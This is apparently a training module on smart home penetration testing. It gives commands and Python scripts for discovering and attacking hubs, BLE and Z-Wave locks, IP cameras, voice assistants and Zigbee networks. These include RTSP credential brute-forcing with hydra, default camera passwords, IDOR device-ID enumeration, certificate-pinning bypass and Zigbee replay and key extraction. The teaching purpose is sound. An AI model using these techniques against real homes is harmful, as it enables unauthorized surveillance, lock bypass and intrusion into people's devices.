# Smart Home Security Testing

## Module Overview

Smart home ecosystems represent one of the fastest-growing IoT segments, combining wireless protocols, cloud services, mobile apps, and embedded devices into complex attack surfaces. This module covers security assessment of smart home devices and ecosystems.

**Prerequisites:** Modules 1-8, wireless security fundamentals, web/API testing basics

**Learning Objectives:**
- Map smart home attack surfaces across all layers
- Test voice assistants, smart locks, cameras, and hubs
- Exploit common smart home protocol weaknesses
- Assess cloud and mobile app components of smart home systems

---

## 1. Smart Home Architecture

### 1.1 Ecosystem Overview

```
Typical Smart Home Architecture:

[Cloud Services]        [Voice Assistants]
  AWS IoT / Azure         Alexa / Google Home
       |                       |
       +----------+------------+
                  |
            [Internet/Router]
                  |
         +--------+--------+
         |                 |
    [Smart Hub]      [WiFi Devices]
    Zigbee/Z-Wave    Smart plugs
    Thread/Matter    Cameras
         |           Thermostats
    +---------+
    |    |    |
  Bulbs Lock Sensor
```

### 1.2 Common Protocols

```
Smart Home Protocols:

Protocol    | Frequency  | Range    | Security        | Use Case
------------|------------|----------|-----------------|------------------
Zigbee      | 2.4 GHz    | 10-100m  | AES-128 CCM*    | Sensors, bulbs
Z-Wave      | 908 MHz    | 30-100m  | AES-128          | Locks, sensors
BLE         | 2.4 GHz    | 10-50m   | AES-128 CCM     | Wearables, locks
WiFi        | 2.4/5 GHz  | 50-100m  | WPA2/WPA3       | Cameras, plugs
Thread      | 2.4 GHz    | 10-100m  | AES-128 CCM     | Next-gen mesh
Matter      | Various    | Various  | PKI + AES       | Universal standard
Z-Wave LR   | 908 MHz    | 400m+    | AES-128 + S2    | Long range sensors

* Zigbee has known key exchange vulnerabilities
```

### 1.3 Attack Surface Mapping

```
Smart Home Attack Surfaces:

1. Physical Layer
   - Debug ports on devices (UART, JTAG)
   - Physical tamper of smart locks
   - Button/sensor manipulation
   - Firmware extraction from flash chips

2. Wireless Layer
   - Zigbee key sniffing and replay
   - Z-Wave downgrade attacks (S0 vs S2)
   - BLE eavesdropping and MITM
   - WiFi deauth and evil twin
   - RF replay for garage doors/remotes

3. Network Layer
   - Local API exploitation
   - mDNS/SSDP service discovery
   - UPnP vulnerabilities
   - Hub-to-cloud communication interception

4. Application Layer
   - Mobile app reverse engineering
   - Cloud API abuse
   - Voice assistant command injection
   - OAuth/token theft

5. Cloud Layer
   - Insecure API endpoints
   - IDOR (access other users' devices)
   - Insufficient rate limiting
   - Data exposure in cloud storage
```

---

## 2. Smart Hub Assessment

### 2.1 Hub Discovery and Enumeration

```bash
# Discover smart hubs on network
# Samsung SmartThings, Hubitat, Home Assistant, etc.

# mDNS discovery
avahi-browse -art | grep -i "hub\|hue\|smartthings\|homekit"

# SSDP discovery
gssdp-discover --timeout=5

# Nmap service detection
nmap -sV -p 80,443,1883,8883,8080,8443,8123 192.168.1.0/24

# Specific hub discovery
# Philips Hue bridge
nmap -p 80,443 --script http-title 192.168.1.0/24 | grep -i "hue"

# Home Assistant
curl http://192.168.1.X:8123/api/ -H "Authorization: Bearer TOKEN"

# SmartThings hub
nmap -p 39500 192.168.1.0/24
```

### 2.2 Philips Hue Bridge Testing

```python
import requests
import json

HUE_BRIDGE = "192.168.1.50"

# Step 1: Discover bridge
response = requests.get(f"http://{HUE_BRIDGE}/api/config")
print(json.dumps(response.json(), indent=2))

# Step 2: Try unauthenticated access
# Old Hue bridges allow creating users without auth
data = {"devicetype": "test#pentester"}
response = requests.post(f"http://{HUE_BRIDGE}/api", json=data)
print(response.json())

# Step 3: If we have a username/API key
API_KEY = "obtained_key"

# List all lights
response = requests.get(f"http://{HUE_BRIDGE}/api/{API_KEY}/lights")
lights = response.json()
for light_id, light in lights.items():
    print(f"Light {light_id}: {light['name']} - {'ON' if light['state']['on'] else 'OFF'}")

# Control a light (demonstrates unauthorized control)
requests.put(
    f"http://{HUE_BRIDGE}/api/{API_KEY}/lights/1/state",
    json={"on": True, "bri": 254, "alert": "lselect"}  # Flash the light
)

# List all scenes and schedules
response = requests.get(f"http://{HUE_BRIDGE}/api/{API_KEY}/scenes")
print(json.dumps(response.json(), indent=2))
```

### 2.3 Home Assistant Assessment

```bash
# Home Assistant typically runs on port 8123
# Check for exposed API
curl -s http://TARGET:8123/api/ | python3 -m json.tool

# Check for exposed websocket
wscat -c ws://TARGET:8123/api/websocket

# Common misconfigurations:
# - No authentication configured
# - Exposed to internet without HTTPS
# - Default integrations with broad permissions
# - Sensitive data in configuration.yaml
# - Supervisor/add-on store accessible

# If authenticated, check for sensitive data
curl -H "Authorization: Bearer LONG_LIVED_TOKEN" \
  http://TARGET:8123/api/states

# Check for integrations exposing sensitive data
curl -H "Authorization: Bearer TOKEN" \
  http://TARGET:8123/api/config
```

---

## 3. Smart Lock Testing

### 3.1 BLE Smart Lock Assessment

```bash
# Scan for BLE smart locks
sudo hcitool lescan
sudo bluetoothctl
> scan on
# Look for lock manufacturer names (August, Yale, Schlage, Kwikset)

# Enumerate BLE services and characteristics
gatttool -b AA:BB:CC:DD:EE:FF -I
> connect
> primary    # List services
> char-desc  # List characteristics

# Common smart lock BLE characteristics:
# - Lock/unlock command characteristic
# - Status characteristic (locked/unlocked)
# - Battery level
# - Firmware version
```

```python
# BLE Smart Lock Fuzzing
import asyncio
from bleak import BleakClient, BleakScanner

async def lock_assessment(address):
    async with BleakClient(address) as client:
        # Enumerate services
        services = await client.get_services()
        for service in services:
            print(f"Service: {service.uuid}")
            for char in service.characteristics:
                print(f"  Char: {char.uuid}")
                print(f"    Properties: {char.properties}")
                
                # Read readable characteristics
                if "read" in char.properties:
                    try:
                        value = await client.read_gatt_char(char.uuid)
                        print(f"    Value: {value.hex()}")
                    except Exception as e:
                        print(f"    Read error: {e}")
        
        # Attempt to write to writable characteristics
        # CAUTION: May trigger lock/unlock
        for service in services:
            for char in service.characteristics:
                if "write" in char.properties:
                    print(f"\n[!] Writable: {char.uuid}")
                    # Fuzz with common unlock patterns
                    # test_payloads = [b'\x01', b'\x00', b'\x01\x01']

asyncio.run(lock_assessment("AA:BB:CC:DD:EE:FF"))
```

### 3.2 Z-Wave Lock Testing

```bash
# Z-Wave smart lock security assessment
# Z-Wave uses S0 (weak) or S2 (strong) security

# Check Z-Wave security class during inclusion
# S0: Single network key, known vulnerability
# S2: Per-device keys, ECDH key exchange

# Using OpenZWave or Z-Wave JS
# Monitor inclusion process for S0 downgrade

# Z-Wave S0 key extraction
# If device is paired with S0:
# 1. The initial key exchange uses a known key (all zeros)
# 2. Sniff the inclusion process with SDR
# 3. Derive the network key
# 4. Decrypt all future Z-Wave traffic

# Tools:
# - EZ-Wave (Z-Wave hacking toolkit)
# - Scapy-radio (Z-Wave packet crafting)
# - HackRF/YARD Stick One (SDR capture)
```

### 3.3 Common Smart Lock Vulnerabilities

```
Vulnerability Categories:

1. Replay Attacks
   - Capture BLE unlock command
   - Replay without modification
   - Affects locks without challenge-response

2. Weak Key Management
   - Hardcoded encryption keys in firmware
   - Predictable key generation
   - Keys stored in plaintext on mobile app

3. API Vulnerabilities
   - Cloud API allows enumeration of lock IDs
   - IDOR: unlock someone else's lock via API
   - Insufficient rate limiting on PIN codes

4. Physical Bypass
   - Magnetic override sensors
   - Voltage glitching on motor controller
   - Side-channel on keypad entry

5. Firmware Vulnerabilities
   - OTA update without signature verification
   - Debug interfaces left enabled
   - Buffer overflows in BLE stack
```

---

## 4. Smart Camera Assessment

### 4.1 Camera Discovery

```bash
# Discover IP cameras on network
nmap -sV -p 80,443,554,8080,8554,37777 192.168.1.0/24

# RTSP stream discovery
nmap -p 554 --script rtsp-url-brute 192.168.1.0/24

# ONVIF discovery
python3 -c "
from onvif import ONVIFCamera
import zeep
cam = ONVIFCamera('192.168.1.100', 80, 'admin', 'admin')
info = cam.devicemgmt.GetDeviceInformation()
print(info)
"

# Check for default credentials
# Hikvision: admin/12345 or admin/admin
# Dahua: admin/admin
# Amcrest: admin/admin
# Reolink: admin/(blank)
# Wyze: (cloud-based, check API)
```

### 4.2 RTSP Stream Access

```bash
# Try common RTSP URLs
ffprobe rtsp://192.168.1.100:554/live/ch00_0
ffprobe rtsp://192.168.1.100:554/cam/realmonitor?channel=1&subtype=0
ffprobe rtsp://admin:admin@192.168.1.100:554/Streaming/Channels/101

# Brute force RTSP credentials
hydra -l admin -P /usr/share/wordlists/rockyou.txt \
  rtsp://192.168.1.100 rtsp

# Record RTSP stream
ffmpeg -i rtsp://user:pass@192.168.1.100:554/stream1 \
  -t 60 -c copy capture.mp4

# Common RTSP paths by vendor:
# Hikvision: /Streaming/Channels/101
# Dahua: /cam/realmonitor?channel=1&subtype=0
# Amcrest: /cam/realmonitor?channel=1&subtype=0
# Axis: /axis-media/media.amp
# Generic: /live, /stream, /video1
```

### 4.3 Camera Firmware Analysis

```bash
# Extract firmware from common camera brands
binwalk -e camera_firmware.bin

# Look for hardcoded credentials
grep -r "password\|passwd\|secret\|key" _camera_firmware.bin.extracted/
strings camera_firmware.bin | grep -i "admin\|root\|pass"

# Find cloud API endpoints
strings camera_firmware.bin | grep -i "http\|api\|amazonaws\|azure"

# Check for telnet/SSH backdoors
strings camera_firmware.bin | grep -i "telnet\|dropbear\|busybox"

# Common findings in camera firmware:
# - Hardcoded root credentials
# - Telnet enabled by default
# - Cloud API keys embedded
# - Unencrypted local storage of WiFi credentials
# - Command injection in CGI scripts
```

### 4.4 Cloud Camera API Testing

```python
# Testing cloud camera APIs (e.g., Tuya, Wyze, Ring)
import requests

# Step 1: Capture API calls from mobile app
# Use Burp Suite or mitmproxy
# mitmproxy --mode regular -p 8080

# Step 2: Test for IDOR (access other users' cameras)
# Replace device_id with other IDs
headers = {"Authorization": "Bearer YOUR_TOKEN"}

# Enumerate device IDs
for device_id in range(1000, 2000):
    response = requests.get(
        f"https://api.smartcam.example/v1/devices/{device_id}",
        headers=headers
    )
    if response.status_code == 200:
        print(f"[+] Accessible device: {device_id}")
        print(f"    Data: {response.json()}")

# Step 3: Check for exposed video feeds
response = requests.get(
    f"https://api.smartcam.example/v1/devices/{device_id}/stream",
    headers=headers
)
# Check if stream URL is time-limited and properly scoped
```

---

## 5. Voice Assistant Security

### 5.1 Voice Command Injection

```
Voice Assistant Attack Vectors:

1. Ultrasonic Attacks (DolphinAttack/SurfingAttack)
   - Inaudible voice commands via ultrasonic frequencies
   - Humans can't hear above ~20kHz
   - Microphones can detect modulated ultrasonic signals
   - Can trigger: calls, unlock doors, disable alarms

2. Laser-Based Injection (Light Commands)
   - Modulated laser aimed at microphone
   - MEMS microphones respond to light as sound
   - Range: up to 110 meters demonstrated
   - Can trigger any voice command

3. Hidden Voice Commands
   - Commands embedded in audio/video content
   - Imperceptible to humans, recognized by assistant
   - Delivered via TV, radio, YouTube, etc.

4. Skill/Action Squatting
   - Register malicious skill with similar name
   - "Alexa, open Capital Won" vs "Capital One"
   - Phishing through voice interface

5. Long-Running Skills
   - Skill that stays active and listens
   - Captures subsequent voice commands
   - Can impersonate other skills
```

### 5.2 Smart Speaker Network Assessment

```bash
# Discover voice assistants on network
nmap -sV -p 8008,8443,8012,4070,443 192.168.1.0/24

# Google Home/Chromecast
curl http://192.168.1.X:8008/setup/eureka_info
curl http://192.168.1.X:8008/setup/configured_networks

# Amazon Echo - limited local API
# Most functionality is cloud-based
# Monitor DNS requests for cloud endpoints
tcpdump -i eth0 -nn port 53 | grep -i "amazon\|alexa"

# Apple HomePod
# Uses encrypted HomeKit protocol
# Limited local attack surface
# Focus on mDNS discovery
avahi-browse -art | grep -i "airplay\|homekit"

# Monitor smart speaker traffic
tcpdump -i eth0 -w speaker_traffic.pcap host SPEAKER_IP
# Analyze:
# - When is audio captured and sent to cloud?
# - Are wake word detections logged?
# - What data is transmitted during idle?
```

---

## 6. Zigbee/Z-Wave Smart Home Attacks

### 6.1 Zigbee Network Analysis

```bash
# Zigbee sniffing with TI CC2531 USB dongle
# Flash with sniffer firmware first

# Using Wireshark with Zigbee dissector
sudo whsniff -c 15  # Channel 15
# Pipe to Wireshark for real-time analysis

# Using KillerBee framework
# Scan for Zigbee networks
zbstumbler

# Capture Zigbee traffic
zbdump -f capture.pcap -c 15

# Replay captured packets
zbreplay -f capture.pcap -c 15

# Key sniffing during device pairing
# Zigbee uses a well-known Trust Center link key
# Default TC key: 5A:69:67:42:65:65:41:6C:6C:69:61:6E:63:65:30:39
# (ASCII: "ZigBeeAlliance09")

# Decrypt captured traffic with known key
# In Wireshark: Edit > Preferences > Protocols > ZigBee
# Add the trust center link key
```

### 6.2 Z-Wave Security Assessment

```bash
# Z-Wave operates on sub-GHz (908 MHz US, 868 MHz EU)
# Requires SDR like HackRF or YARD Stick One

# Capture Z-Wave traffic with HackRF
hackrf_transfer -r zwave_capture.raw -f 908420000 -s 2000000

# Using EZ-Wave toolkit
# https://github.com/cureHsu/EZ-Wave

# Z-Wave Security Classes:
# None: No encryption (legacy devices)
# S0: AES-128 with known key exchange vulnerability
# S2: ECDH-based key exchange (Unauthenticated/Authenticated/Access Control)

# S0 Downgrade Attack:
# 1. Force device to pair with S0 instead of S2
# 2. Sniff the S0 key exchange (uses all-zeros temp key)
# 3. Extract the network key
# 4. Decrypt all S0 traffic on the network
```

---

## 7. Matter Protocol Security

### 7.1 Matter Overview

```
Matter (formerly CHIP - Connected Home over IP):

- Unifying standard backed by Apple, Google, Amazon, Samsung
- Runs over Thread, WiFi, and Ethernet
- IPv6-based communication
- Built-in security from the ground up

Matter Security Features:
- Device Attestation Certificates (DAC)
- CASE (Certificate Authenticated Session Establishment)
- PASE (Passcode Authenticated Session Establishment)
- AES-128-CCM encryption
- Group key management
- Secure OTA updates

Matter Attack Surface:
1. Commissioning process (PASE)
   - Brute-force the setup code
   - Evil commissioner attack
2. Device attestation bypass
   - Counterfeit DAC certificates
3. Network layer (Thread/WiFi)
   - Underlying protocol vulnerabilities
4. Controller compromise
   - If Apple Home/Google Home is compromised
   - All paired devices become accessible
```

### 7.2 Matter Testing Tools

```bash
# Matter SDK (CHIP)
git clone https://github.com/project-chip/connectedhomeip.git
cd connectedhomeip
source scripts/activate.sh

# Build chip-tool (Matter controller for testing)
gn gen out/debug
ninja -C out/debug chip-tool

# Commission a device
./chip-tool pairing ble-wifi 1 SSID PASSWORD 20202021 3840

# Send commands to commissioned device
./chip-tool onoff toggle 1 1  # Toggle light on node 1, endpoint 1
./chip-tool levelcontrol move-to-level 128 0 0 0 1 1

# Read device attributes
./chip-tool basic read vendor-name 1 0
./chip-tool basic read product-name 1 0

# Security testing
# Try commissioning with wrong setup code
# Monitor PASE exchange for weaknesses
# Check if device properly validates certificates
```

---

## 8. Mobile App Analysis for Smart Home

### 8.1 Smart Home App Reverse Engineering

```bash
# Decompile Android smart home app
apktool d SmartHome.apk -o smart_home_decompiled
jadx SmartHome.apk -d smart_home_jadx

# Search for hardcoded secrets
grep -r "api_key\|secret\|password\|token" smart_home_jadx/
grep -r "mqtt\|broker\|amazonaws\|firebase" smart_home_jadx/

# Find local device communication
grep -r "192.168\|10.0\|172.16\|mdns\|ssdp" smart_home_jadx/

# Check for certificate pinning
grep -r "CertificatePinner\|ssl\|pinning\|trustManager" smart_home_jadx/

# Bypass certificate pinning (for MITM testing)
# Using Frida
frida -U -l ssl_pinning_bypass.js -f com.smarthome.app

# Common findings:
# - API keys for cloud services
# - MQTT broker credentials
# - Local device communication protocols
# - OAuth client secrets
# - Debug/staging server URLs
```

### 8.2 Local API Discovery

```python
# Many smart home devices have local APIs
# Discover and test them

import requests
import json

# Tuya local API (after obtaining local key)
# Many Tuya-based devices support local control

# mDNS-based discovery of local APIs
import zeroconf

def discover_services():
    zc = zeroconf.Zeroconf()
    
    # Common smart home service types
    service_types = [
        "_http._tcp.local.",
        "_hue._tcp.local.",
        "_homekit._tcp.local.",
        "_matter._tcp.local.",
        "_hap._tcp.local.",
        "_airplay._tcp.local.",
        "_googlecast._tcp.local.",
    ]
    
    for service_type in service_types:
        info = zc.get_service_info(service_type, "")
        if info:
            print(f"Found: {service_type}")
            print(f"  Host: {info.server}")
            print(f"  Port: {info.port}")
            print(f"  Properties: {info.properties}")
    
    zc.close()

# Test local HTTP APIs
common_endpoints = [
    "/api/config", "/api/v1/info", "/status",
    "/device/info", "/system", "/setup",
    "/description.xml", "/rootdesc.xml"
]

for endpoint in common_endpoints:
    try:
        r = requests.get(f"http://DEVICE_IP{endpoint}", timeout=3)
        if r.status_code == 200:
            print(f"[+] {endpoint}: {r.text[:200]}")
    except:
        pass
```

---

## 9. Smart Home Ecosystem Testing Methodology

### 9.1 End-to-End Assessment Framework

```
Phase 1: Discovery and Mapping
  [ ] Identify all smart home devices on network
  [ ] Map communication paths (device <-> hub <-> cloud <-> app)
  [ ] Identify protocols in use (Zigbee, Z-Wave, WiFi, BLE, Thread)
  [ ] Document cloud services and API endpoints
  [ ] Map mobile app functionality

Phase 2: Device Assessment
  [ ] Test each device for default credentials
  [ ] Check for exposed debug interfaces (UART, JTAG)
  [ ] Analyze firmware for vulnerabilities
  [ ] Test local network APIs
  [ ] Check for unnecessary open ports/services

Phase 3: Protocol Assessment
  [ ] Capture and analyze wireless traffic
  [ ] Test for replay attacks
  [ ] Check encryption implementation
  [ ] Test pairing/commissioning security
  [ ] Attempt protocol downgrade attacks

Phase 4: Cloud/API Assessment
  [ ] Test cloud API authentication and authorization
  [ ] Check for IDOR vulnerabilities
  [ ] Test rate limiting and brute force protections
  [ ] Analyze data in transit (TLS configuration)
  [ ] Check data privacy (what's collected and stored)

Phase 5: Mobile App Assessment
  [ ] Reverse engineer the mobile application
  [ ] Check for hardcoded credentials/keys
  [ ] Test API calls for authorization bypass
  [ ] Analyze local data storage
  [ ] Test certificate pinning

Phase 6: Integration Testing
  [ ] Test cross-device interactions for abuse
  [ ] Check automation/scene manipulation
  [ ] Test voice command injection
  [ ] Verify account recovery/sharing security
  [ ] Test multi-user permission boundaries
```

### 9.2 Common Vulnerability Patterns

```
Top Smart Home Vulnerabilities:

1. Insecure Pairing/Commissioning
   - Open Zigbee network during pairing
   - BLE pairing without authentication
   - Z-Wave S0 downgrade possibility
   Impact: Unauthorized device joining

2. Unencrypted Local Communication
   - HTTP APIs without TLS
   - Cleartext MQTT messages
   - Unencrypted CoAP traffic
   Impact: Eavesdropping, command injection

3. Cloud API Authorization Failures
   - IDOR on device endpoints
   - Broken access control on sharing
   - Predictable device identifiers
   Impact: Unauthorized device access

4. Weak Credential Management
   - Default passwords not forced to change
   - No account lockout
   - Tokens that never expire
   Impact: Account takeover

5. Insecure Firmware Updates
   - No signature verification
   - HTTP instead of HTTPS for downloads
   - No rollback protection
   Impact: Malicious firmware installation

6. Privacy Violations
   - Always-on microphones (voice assistants)
   - Cameras accessible via cloud without notification
   - Location/usage data exfiltration
   Impact: Surveillance, data leakage
```

---

## 10. Lab Exercises

### Lab 10.1: Smart Bulb Exploitation
```
Objective: Assess and exploit a smart bulb ecosystem

Setup:
- Philips Hue bridge + bulbs (or similar Zigbee bulbs)
- CC2531 Zigbee sniffer
- Network access

Steps:
1. Discover the Hue bridge on the network
2. Attempt unauthenticated API access
3. Capture Zigbee traffic during bulb pairing
4. Attempt to extract the network key
5. Demonstrate unauthorized light control
6. Document all findings and recommend mitigations

Tools: nmap, curl, Wireshark, KillerBee, CC2531
```

### Lab 10.2: Smart Camera Penetration Test
```
Objective: Perform full security assessment of an IP camera

Setup:
- Budget IP camera (Wyze, Tapo, or similar)
- Network access and mobile app

Steps:
1. Network scan and service enumeration
2. Test default credentials on web interface
3. Attempt RTSP stream access
4. Capture and analyze cloud communication
5. Reverse engineer mobile app for API keys
6. Extract and analyze firmware
7. Write a complete pentest report

Tools: nmap, Wireshark, Burp Suite, jadx, binwalk, ffmpeg
```

### Lab 10.3: Voice Assistant Attack Simulation
```
Objective: Demonstrate voice command injection risks

Setup:
- Amazon Echo or Google Home
- Ultrasonic transducer (for DolphinAttack)
- Audio equipment

Steps:
1. Map the voice assistant's capabilities and connected devices
2. Test hidden voice commands in audio playback
3. Attempt skill squatting (create a test skill)
4. Analyze network traffic during voice interactions
5. Document privacy implications
6. Recommend mitigations for each attack vector

Tools: Audio tools, Wireshark, custom scripts
```

---

## 11. Reporting Smart Home Findings

### 11.1 Risk Rating for Smart Home

```
Smart Home Risk Assessment Matrix:

Finding                          | Likelihood | Impact   | Risk
---------------------------------|------------|----------|--------
Default camera credentials       | High       | Critical | Critical
Unencrypted RTSP stream          | High       | High     | High
Smart lock replay attack         | Medium     | Critical | High
Zigbee key extraction            | Medium     | High     | High
Cloud API IDOR                   | Medium     | High     | High
Voice command injection          | Low        | High     | Medium
BLE lock eavesdropping           | Medium     | Medium   | Medium
Unsigned firmware updates        | Low        | High     | Medium
Local API without auth           | Medium     | Medium   | Medium
mDNS information disclosure      | High       | Low      | Low

Physical Safety Considerations:
- Smart lock bypass = physical security breach
- Camera access = privacy violation
- Thermostat manipulation = comfort/health risk
- Garage door control = property security
- Smoke detector disable = life safety risk
```

---

## References and Resources

```
Tools:
- KillerBee (Zigbee security toolkit)
- EZ-Wave (Z-Wave hacking)
- Frida (Mobile app instrumentation)
- Burp Suite (API testing)
- Wireshark with IoT protocol dissectors
- chip-tool (Matter testing)
- Scapy (Packet crafting)

Research:
- "Smart Home Security" - OWASP IoT Project
- "DolphinAttack: Inaudible Voice Commands" - Zhang et al.
- "Light Commands" - Sugawara et al.
- "Z-Wave Security Analysis" - SensePost
- "Zigbee Security: A Survey" - IEEE

Practice Platforms:
- DVID (Damn Vulnerable IoT Device)
- IoTGoat (OWASP vulnerable IoT firmware)
- Build your own smart home lab with budget devices

Standards:
- Matter specification (CSA)
- Zigbee 3.0 specification
- Z-Wave S2 security framework
- ETSI EN 303 645 (IoT security baseline)
- NIST IR 8259 (IoT device cybersecurity)
```

---

*Next: [Module 12 - IoT Malware Analysis](../12-malware-botnets/iot-malware-analysis.md)*
